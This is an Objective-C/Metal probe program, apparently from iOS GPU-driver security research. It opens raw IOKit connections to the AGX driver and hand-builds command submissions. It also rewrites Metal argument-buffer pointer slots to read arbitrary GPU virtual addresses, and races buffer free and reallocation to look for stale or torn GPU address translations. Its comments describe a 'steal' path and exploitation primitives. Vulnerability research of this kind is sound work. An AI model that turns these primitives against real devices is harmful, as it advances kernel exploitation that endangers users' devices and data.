// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// ARGBUF_GVA — Session 21. The bottleneck was mis-stated by us.
//
// FIRST-PRINCIPLES REFRAME (external evidence, not guesswork):
//   "clean"      = property of WHERE THE COMMAND STREAM COMES FROM
//   "reads mem"  = property of WHERE THE DATA POINTER COMES FROM
// These are ORTHOGONAL. We kept hunting for one command id satisfying both,
// which is the same carrier-vs-property error corrected in Session 19.
//
// External fine-grained sources pulled this round:
//  - Kurt-228/ios27-research docs/agx_queue_execution.md §8.6 (final verdict):
//    a hand-built raw sel-25 stream can NEVER execute. The packed device
//    command stream grammar lives ONLY in the AGXMetal userland encoders;
//    the kext's parseAndValidate checks bounds/counters, not semantics.
//    => decoding id=2/id=4 layouts further is a dead end. Stop.
//  - Kurt-228 docs/agx_blit_stream.md: even Metal's blit COPY is a CDM compute
//    dispatch running the built-in MSL kernel copy_buffer; src/dst GPUVAs ride
//    in a driver table. So "a GPU command that reads memory" IS a compute pass.
//  - kevinisgoated24-spec/KernelResearch metal_fuzz.swift: Metal argument
//    buffers ENCODE GPU RESOURCE HANDLES = raw 64-bit buffer GPU VAs. A shader
//    reading through the argument buffer makes the GPU dereference those VAs.
//  - rowanwang67 runtime_validation/UAT_DEKKER...: sel 8 with inb+32 (requested
//    GVA) and inb+40 (length) non-zero triggers IOGPUResource::mapAtAddressLength
//    fixed-address mapping; they then read those fixed GVAs with GPU COMPUTE.
//    Accepted fixed-GVA window on p_uc: [0x1600000000, 0x8000000000), high
//    alignment (4GB multiples pass). sel 11 mode 5 = make-resident.
//
// => THE ANSWER: generate the command stream with the LEGAL Metal encoder
//    (so it executes cleanly), and supply the address by rewriting the
//    argument buffer's .pointer slot to our raw GVA (so it reads OUR address).
//    Two orthogonal properties satisfied by two different means. No new
//    kernel command id needed, no entitlement, no KRW.
//
// This probe PROVES the mechanism in stages, each with a hard gate:
//   P0  argument-buffer pointer slot really is a raw GPU VA (sentinel scan)
//   P1  baseline: shader reads through argBuf -> must return our own canary
//   P2  rewrite the slot to a SECOND buffer's VA -> must return THAT canary
//       (proves the GPU dereferences the slot value, not a cached binding)
//   P3  fixed-GVA raw resource via sel 8 (inb+32/+40), then rewrite slot to it
//       -> real GPU read of a raw fixed GVA, clean, no block replay.
// Every stage checks recoveryCount delta and command-buffer status.

static id<MTLComputePipelineState> gArgPSO;

static int setupArgPSO(void) {
    // Shader dereferences the pointer INSIDE the argument buffer.
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "struct Args { device const uint* p; };\n"
                     "kernel void rd(device Args& a [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = a.p[gid];\n"
                     "}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[gDev newLibraryWithSource:src options:nil error:&err];
    if(!lib){ logline("argPSO lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn=[lib newFunctionWithName:@"rd"];
    if(!fn) return -1;
    gArgPSO=[gDev newComputePipelineStateWithFunction:fn error:&err];
    if(!gArgPSO){ logline("argPSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Read N uints THROUGH the argument buffer into dst. Legal Metal submission.
static int argRead(id<MTLBuffer> argBuf, id<MTLBuffer> dst, NSUInteger n, int* outStatus){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
    [en setComputePipelineState:gArgPSO];
    [en setBuffer:argBuf offset:0 atIndex:0];
    [en setBuffer:dst offset:0 atIndex:1];
    // make both the argBuf and dst resident; the TARGET is reached only via the
    // encoded pointer, which is exactly the mechanism under test.
    [en useResource:argBuf usage:MTLResourceUsageRead];
    NSUInteger tg=MIN((NSUInteger)64,n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    if(outStatus) *outStatus=(int)cb.status;
    return (cb.status==MTLCommandBufferStatusCompleted)?0:-1;
}

// REMAP_SPAN — Session 23. First principles, NOT a port of any upstream recipe.
//
// Reframe of the question:
//   va_reuse Q2 proved a freed buffer's VA stays GPU-readable >=10s. That is a
//   DEFERRED-UNMAP window. But the security-relevant question is not "how long
//   does a dead mapping live" — it is:
//     WHEN THE SAME VA GETS REMAPPED TO DIFFERENT PHYSICAL PAGES, DOES A
//     CONCURRENT READER SEE THE OLD OR THE NEW TRANSLATION, AND CAN IT SEE
//     A MIX (torn) WITHIN ONE DISPATCH?
//   That is exactly the UAT/TLBI race property, expressed with LEGAL carriers
//   only: free + realloc on the SAME VA (LIFO proven), read via the proven
//   clean arbitrary-GVA argbuf primitive. No sel 11, no raw cmd ids, no ABI
//   guessing. The carrier is ordinary Metal; the PROPERTY under test is
//   translation coherence across remap.
//
// Design:
//   S1 (span): tight free->realloc loop on the same VA, K rounds. After each
//      realloc, one 64-thread dispatch reads the VA. Classify: new-canary /
//      old-canary / zero / other. A single dispatch returning BOTH canaries
//      = torn translation observed (per-thread TLB divergence).
//   S2 (concurrency): reader dispatches in flight on queue R while queue W
//      does free->realloc churn (fill new canary via blit). Readers are
//      self-contained (argbuf slot rewritten per-submit). Count torn reads.
//   S3 (span bound): if S1 shows all-new (coherent), lengthen the free->read
//      gap with GPU work in between to find whether ordering ever breaks.
//   Hard gates: control read before every round; recoveryCount delta must
//   stay 0; any nonzero delta => abort and report.

static int rdx(id<MTLBuffer> argBuf,uint8_t* ap,int off,uint64_t gva,
               id<MTLBuffer> dst,NSUInteger N,uint32_t can,int* h,int* z,int* o,int* st){
    *(uint64_t*)(ap+off)=gva;
    memset(dst.contents,0,N*sizeof(uint32_t));
    int ok=argRead(argBuf,dst,N,st);
    uint32_t* dp=(uint32_t*)dst.contents;
    int a=0,b=0,c=0;
    for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
        if(v==(can|i))a++; else if(v==0)b++; else c++;}
    *h=a;*z=b;*o=c; return ok;
}
static uint64_t gvax(id<MTLBuffer> b, MTLArgumentDescriptor* d, int off){
    id<MTLBuffer> sc=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(sc.contents,0x55,64);
    id<MTLArgumentEncoder> a=[gDev newArgumentEncoderWithArguments:@[d]];
    [a setArgumentBuffer:sc offset:0]; [a setBuffer:b offset:0 atIndex:0];
    return *(uint64_t*)((uint8_t*)sc.contents+off);
}
static void fillx(id<MTLBuffer> priv,id<MTLBuffer> stage,size_t bytes){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
    [be copyFromBuffer:stage sourceOffset:0 toBuffer:priv destinationOffset:0 size:bytes];
    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
}

// classify one read against TWO canaries: returns counts
static void classify2(uint32_t* dp,NSUInteger N,uint32_t oldC,uint32_t newC,
                      int* nOld,int* nNew,int* nZero,int* nOther){
    int a=0,b=0,c=0,e=0;
    for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
        if(v==(newC|i))b++; else if(v==(oldC|i))a++;
        else if(v==0)c++; else e++;}
    *nOld=a;*nNew=b;*nZero=c;*nOther=e;
}

static void run(void){
    NSString *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"remap_span.log"] UTF8String],"w");
    logline("REMAP_SPAN begin — translation coherence across same-VA remap\n");
    if(setupMetal()!=0||setupArgPSO()!=0){logline("setup fail\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    const NSUInteger N=64; const size_t BYTES=N*sizeof(uint32_t);
    const uint32_t MINE=0xAAAA0000u;
    MTLArgumentDescriptor* d=[MTLArgumentDescriptor argumentDescriptor];
    d.index=0; d.dataType=MTLDataTypePointer; d.access=MTLArgumentAccessReadOnly;
    id<MTLBuffer> ctrl=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> stage=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++) ((uint32_t*)ctrl.contents)[i]=MINE|i;
    id<MTLBuffer> argBuf=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(argBuf.contents,0x55,64);
    id<MTLArgumentEncoder> ae=[gDev newArgumentEncoderWithArguments:@[d]];
    [ae setArgumentBuffer:argBuf offset:0]; [ae setBuffer:ctrl offset:0 atIndex:0];
    uint8_t* ap=(uint8_t*)argBuf.contents;
    int off=0; for(int q=0;q<8;q++){ if(*(uint64_t*)(ap+q*8)!=0x5555555555555555ULL){off=q*8;break;} }
    uint64_t ctrlGVA=*(uint64_t*)(ap+off);
    int h,z,o,st;
    rdx(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
    logline("GATE control hit=%d/%lu rec=%llu\n",h,(unsigned long)N,(unsigned long long)r0);
    if(h!=(int)N){logline("GATE FAIL\n");fclose(lf);_exit(2);}

    // ---- S1: sequential free->realloc->read, K rounds, two alternating canaries
    const int K=40;
    uint32_t canA=0x11110000u, canB=0x22220000u;
    uint64_t va=0; int reuseCnt=0, tornCnt=0, staleCnt=0, coherentCnt=0, zeroCnt=0;
    uint64_t firstVA=0;
    for(int k=0;k<K;k++){
        uint32_t oldC=(k%2==0)?canA:canB, newC=(k%2==0)?canB:canA;
        uint64_t prevVA=va;
        @autoreleasepool {
            id<MTLBuffer> V=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
            va=gvax(V,d,off);
            if(k==0) firstVA=va;
            if(va==prevVA) reuseCnt++;
            for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=newC|i;
            fillx(V,stage,BYTES);
            // read immediately after remap+fill: which translation wins?
            *(uint64_t*)(ap+off)=va;
            memset(dst.contents,0,BYTES);
            argRead(argBuf,dst,N,&st);
            int nOld,nNew,nZero,nOther;
            classify2((uint32_t*)dst.contents,N,oldC,newC,&nOld,&nNew,&nZero,&nOther);
            if(nOld>0&&nNew>0){tornCnt++;
                logline("S1 k=%d TORN old=%d new=%d zero=%d other=%d va=%#llx\n",
                        k,nOld,nNew,nZero,nOther,(unsigned long long)va);}
            else if(nOld==(int)N){staleCnt++;
                if(k<5||staleCnt<4) logline("S1 k=%d STALE-ALL old=%d va=%#llx\n",k,nOld,(unsigned long long)va);}
            else if(nNew==(int)N){coherentCnt++;}
            else if(nZero==(int)N){zeroCnt++;}
            else if(k<5) logline("S1 k=%d MIX old=%d new=%d zero=%d other=%d\n",k,nOld,nNew,nZero,nOther);
            V=nil;
        }
        // periodic control + fault check
        if(k%10==9){
            rdx(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
            uint64_t rc=readRecoveryCount();
            logline("S1 k=%d ctrl=%d recDelta=%lld\n",k,h,(long long)(rc-r0));
            if(h!=(int)N||rc!=r0){logline("S1 ABORT: control/fault contamination\n");break;}
        }
    }
    logline("S1 SUMMARY rounds=%d reuse=%d coherent=%d staleAll=%d TORN=%d zero=%d firstVA=%#llx lastVA=%#llx\n",
            K,reuseCnt,coherentCnt,staleCnt,tornCnt,zeroCnt,
            (unsigned long long)firstVA,(unsigned long long)va);

    // ---- S2: concurrent reader vs remap churn on a second queue ----
    id<MTLCommandQueue> qW=[gDev newCommandQueue];
    const int R=200;
    int torn2=0, old2=0, new2=0, zero2=0, oth2=0, done2=0;
    uint64_t va2=0;
    // seed one private buffer so va2 is established
    @autoreleasepool {
        id<MTLBuffer> V0=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
        va2=gvax(V0,d,off);
        for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=canA|i;
        fillx(V0,stage,BYTES);
        V0=nil;
    }
    // writer thread: free->realloc->fill loop (Metal objects confined to this thread's pool)
    dispatch_group_t grp=dispatch_group_create();
    dispatch_queue_t wq=dispatch_queue_create("remap.writer",DISPATCH_QUEUE_SERIAL);
    __block int wRounds=0; __block uint64_t wVA=va2; __block uint32_t wCan=canA;
    dispatch_group_async(grp,wq,^{
        for(int j=0;j<R;j++){
            @autoreleasepool {
                uint32_t nc=(j%2==0)?canB:canA;
                id<MTLBuffer> V=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
                uint64_t v=gvax(V,d,off);
                for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=nc|i;
                id<MTLCommandBuffer> cb=[qW commandBuffer];
                id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
                [be copyFromBuffer:stage sourceOffset:0 toBuffer:V destinationOffset:0 size:BYTES];
                [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
                wVA=v; wCan=nc; wRounds=j+1;
                V=nil;
            }
        }
    });
    // reader: tight dispatch loop on the SAME va2 while writer churns
    for(int j=0;j<R*4;j++){
        *(uint64_t*)(ap+off)=va2;
        memset(dst.contents,0,BYTES);
        if(argRead(argBuf,dst,N,&st)!=0) continue;
        done2++;
        int nOld,nNew,nZero,nOther;
        // classify against BOTH canaries regardless of phase
        classify2((uint32_t*)dst.contents,N,canA,canB,&nOld,&nNew,&nZero,&nOther);
        int both=(nOld>0&&nNew>0);
        if(both) torn2++;
        else if(nZero==(int)N) zero2++;
        else if(nOther>0) oth2++;
        else if(nOld>0) old2++; else new2++;
        if(j%160==159){
            uint64_t rc=readRecoveryCount();
            if(rc!=r0){logline("S2 ABORT recDelta=%lld at j=%d\n",(long long)(rc-r0),j);break;}
        }
    }
    dispatch_group_wait(grp,dispatch_time(DISPATCH_TIME_NOW,5*NSEC_PER_SEC));
    logline("S2 SUMMARY reads=%d writerRounds=%d canA-only=%d canB-only=%d TORN=%d zero=%d other=%d va=%#llx\n",
            done2,wRounds,old2,new2,torn2,zero2,oth2,(unsigned long long)va2);
    rdx(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
    uint64_t rz=readRecoveryCount();
    logline("FINAL ctrl=%d recovery=%llu totalDelta=%lld\n",h,(unsigned long long)rz,(long long)(rz-r0));
    logline("REMAP_SPAN done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
